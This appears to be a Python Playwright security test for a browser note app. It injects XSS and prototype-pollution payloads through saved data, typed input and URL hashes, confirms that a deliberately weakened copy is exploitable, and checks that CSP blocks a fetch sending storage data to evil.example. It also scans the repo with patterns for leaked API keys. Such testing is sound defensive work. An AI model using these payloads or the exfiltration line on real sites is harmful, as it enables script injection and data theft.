"""攻撃のテスト。壊れた・細工された保存データや入力を入れ、何も動かず、メモも消えないことを確かめる。
node tools/build.mjs && python3 tests/security_test.py"""
import json, pathlib, re, shutil, sys, tempfile
from playwright.sync_api import sync_playwright
from serve import ROOT, start

ok = [0, 0]
def t(name, cond, x=''):
    ok[0 if cond else 1] += 1; print('○' if cond else '×', name, '' if cond else x)

HIT = 'window.__hit=(window.__hit||0)+1'
EVIL = [f'<img src=x onerror="{HIT}">', f'"><svg onload="{HIT}">', f"'\" onmouseover=\"{HIT}\" autofocus onfocus=\"{HIT}\" x=\"", f'<script>{HIT}</script>',
        f'javascript:{HIT}', f'</textarea><iframe srcdoc="<script>parent.{HIT}</script>">', '${' + HIT + '}', f'</title><style>*{{display:none}}</style>', '\u202e\u0000\ud800<b>', 'url(https://evil.example/x)']
def note(i, **k): return {'id': f'n{i}', 'title': f'T{i}', 'text': f'body {i}', 'at': 1.7e12 + i, 'seen': 1.7e12, 'look': i % 50, **k}

def stores():
    yield '題名と本文', {'v': 1, 'cur': 'n0', 'notes': [note(i, title=e, text=e + '\n' + e) for i, e in enumerate(EVIL)], 'gone': [], 'ord': {'at': 1, 'ids': []}, 'set': {}}
    for f in ['id', 'look', 'at', 'seen', 'extra']:
        yield 'メモの' + f, {'v': 1, 'cur': EVIL[0], 'notes': [note(99)] + [note(i, **{f: e}) for i, e in enumerate(EVIL)]}
    for f in ['night', 'size', 'soundOn', 'keyMode', 'shift', 'sort']:
        for e in [EVIL[1], EVIL[2], {'tall': EVIL[1], 'wide-hw': 1e300}, [EVIL[0]], None, -1, 1e308, {'__proto__': {'x': 1}, 'constructor': 1}]:
            yield f'設定 {f}={str(e)[:20]}', {'v': 1, 'cur': 'n1', 'notes': [note(1)], 'set': {f: e, 'sort': 'new' if f != 'sort' else e}}
    yield '並び順', {'v': 1, 'notes': [note(1), note(2)], 'ord': {'at': 1e300, 'ids': EVIL + [None, {}, '__proto__', 'n1']}, 'set': {'sort': 'mine'}}
    yield '消した印', {'v': 1, 'notes': [note(1)], 'gone': [[e, 1] for e in EVIL] + [['__proto__', 9e15], None, 5, ['constructor', 'x']]}
    for i, bad in enumerate([[], 5, 'x', None, {'notes': 5, 'gone': {}, 'ord': [], 'set': 'x'}, {'notes': [None, 1, [], {}, {'id': 'a'}, note(1)]}]): yield f'形が違う{i}', bad
    yield '極端な数', {'notes': [note(1, at=-1e300), note(2, at=1e300, seen=1e300), note(3, look=-1), note(4, look=49.5), note(5, look=1e9)]}

PROBE = """()=>({hit:window.__hit||0,proto:({}).x,bad:[...document.querySelectorAll('iframe,object,embed,body script:not([src]),#box img:not([src^="data:image/svg+xml"]),[onerror],[onload],[onfocus],[onmouseover]')].map(e=>e.outerHTML.slice(0,120))})"""

def tour(g):
    """データが画面に出る所をひととおり開く"""
    g.wait_for_timeout(120)
    g.evaluate("()=>{for(const b of [...document.querySelectorAll('#list .doc')].slice(0,12)){b.dispatchEvent(new PointerEvent('pointerover',{bubbles:true,pointerType:'mouse'}))}}")
    if g.locator('#find').is_visible():
        g.fill('#find', '<'); g.wait_for_timeout(40); g.fill('#find', '')
    for v in ['title', 'mine', 'long', 'old']:
        g.evaluate("v=>{const s=document.getElementById('sort');s.value=v;s.onchange()}", v)
    d = g.locator('#list .doc')
    if d.count():
        d.first.focus(); g.keyboard.press('Enter'); g.wait_for_timeout(60); g.evaluate("document.getElementById('open').click()"); g.wait_for_timeout(60)
    g.evaluate("()=>{for(const e of document.querySelectorAll('#app *,#box *'))for(const n of ['mouseover','focus'])e.dispatchEvent(new Event(n))}")

def attack(b, url, store, raw=False):
    c = b.new_context(viewport={'width': 412, 'height': 915}); g = c.new_page(); err, out = [], []
    g.on('pageerror', lambda e: err.append(str(e))); g.on('dialog', lambda d: (err.append('dialog'), d.dismiss()))
    g.on('request', lambda r: None if r.url.startswith((url, 'data:', 'blob:', 'https://fonts.')) else out.append(r.url))
    c.route('https://**/*', lambda r: r.abort())
    c.add_init_script("if(!sessionStorage.s){sessionStorage.s=1;localStorage.setItem('twmemo.v1',%s)}" % json.dumps(store if raw else json.dumps(store)))
    g.goto(url); tour(g); r = g.evaluate(PROBE); r.update(err=err, out=out, n=g.locator('#list .doc').count())
    c.close(); return r

with sync_playwright() as p:
    b = p.chromium.launch()
    s, url = start()
    # 攻撃のやり方が正しいことの確認: わざと弱くした写し(HTMLとして入れる+CSPなし)では成立する
    weak = pathlib.Path(tempfile.mkdtemp()) / 'w'; shutil.copytree(ROOT / 'dist', weak); f = weak / 'js/app.js'; src = f.read_text()
    a = "if(x!==undefined)e.textContent=x;"; assert a in src; f.write_text(src.replace(a, "if(x!==undefined)e.innerHTML=x;"))
    first = next(iter(stores()))[1]
    r = attack(b, start(weak, csp=False)[1], first); t('わざと弱くした写しでは攻撃が成立する', r['hit'] > 0, r)
    r = attack(b, start(weak)[1], first); t('弱くした写しでも、CSPがあれば動かない', r['hit'] == 0, r)

    bad = []
    for name, st in stores():
        r = attack(b, url, st)
        if r['hit'] or r['proto'] or r['bad'] or r['err'] or r['out']: bad.append((name, r))
    t('細工した保存データで何も動かない・落ちない', not bad, bad[:4])
    r = attack(b, url, {'v': 1, 'notes': [note(1), note(2), {'id': 5}]}); t('壊れた項目があっても、ほかのメモは残る', r['n'] == 2, r)

    # 読めない保存データは捨てずに退避する
    c = b.new_context(); c.route('https://**/*', lambda r: r.abort()); g = c.new_page()
    c.add_init_script("if(!sessionStorage.s){sessionStorage.s=1;localStorage.setItem('twmemo.v1','{\"notes\":[{\"id\":\"a')}")
    g.goto(url); g.wait_for_timeout(300); t('壊れた保存データの退避', g.evaluate("localStorage.getItem('twmemo.v1.broken')") == '{"notes":[{"id":"a'); c.close()

    # 打ち込み・貼り付け
    c = b.new_context(); c.route('https://**/*', lambda r: r.abort()); g = c.new_page(); err = []; g.on('pageerror', lambda e: err.append(str(e))); g.goto(url); g.click('#add')
    for e in EVIL[:8]: g.fill('#title', e); g.fill('#ta', e * 3)
    g.wait_for_timeout(500); g.click('#open'); tour(g); r = g.evaluate(PROBE); t('打ち込んだ文字は動かない', not r['hit'] and not r['bad'] and not err, (r, err))
    for h in ['#<img src=x onerror=1>', '#note', '#__proto__', '#box', '#%00']: g.evaluate('h=>location.hash=h', h); g.wait_for_timeout(50)
    t('住所の末尾を細工しても落ちない', not err, err)
    # CSPそのもの
    t('その場に書いた文が動かない', g.evaluate("()=>{const s=document.createElement('script');s.textContent='window.__in=1';document.body.append(s);return !window.__in}"))
    t('evalが使えない', g.evaluate("()=>{const s=document.createElement('div');s.setAttribute('onclick','window.__in=1');document.body.append(s);s.click();return !window.__in}"))
    t('よそへ送れない', g.evaluate("()=>fetch('https://evil.example/?'+localStorage.length).then(()=>false,()=>true)"))
    h = g.request.get(url).headers; need = {'content-security-policy': "frame-ancestors 'none'", 'x-frame-options': 'DENY', 'x-content-type-options': 'nosniff', 'referrer-policy': 'no-referrer'}
    t('安全用のヘッダ', all(v in h.get(k, '') for k, v in need.items()) and 'unsafe' not in h['content-security-policy'], h); c.close()

    # 端末がいっぱいのとき・保存を断られたとき
    c = b.new_context(); c.route('https://**/*', lambda r: r.abort()); c.add_init_script("Storage.prototype.setItem=()=>{throw new DOMException('x','QuotaExceededError')}"); g = c.new_page(); err = []; g.on('pageerror', lambda e: err.append(str(e)))
    g.goto(url); g.click('#add'); g.keyboard.type('abc'); g.wait_for_timeout(600); g.click('#open'); g.wait_for_timeout(100); t('保存できないときは知らせる', g.is_visible('#warn') and not err, err); c.close()

    # 公開するファイルに、鍵や個人情報が混ざっていない
    leak = [(str(f.relative_to(ROOT)), m.group(0)[:30]) for f in ROOT.rglob('*') if f.is_file() and not {'.git', 'dist', 'node_modules', '__pycache__'} & set(f.parts) and f.suffix != '.png'
            for m in re.finditer(r'gh[pousr]_\w{20,}|github_pat_\w+|sk-[\w-]{20,}|AKIA[A-Z0-9]{16}|-----BEG[I]N|[\w.]+@(gmail|icloud|yahoo)\.\w+', f.read_text(errors='ignore'))]
    t('鍵や個人情報が混ざっていない', not leak, leak); b.close()
print('合格', ok[0], '不合格', ok[1]); sys.exit(1 if ok[1] else 0)
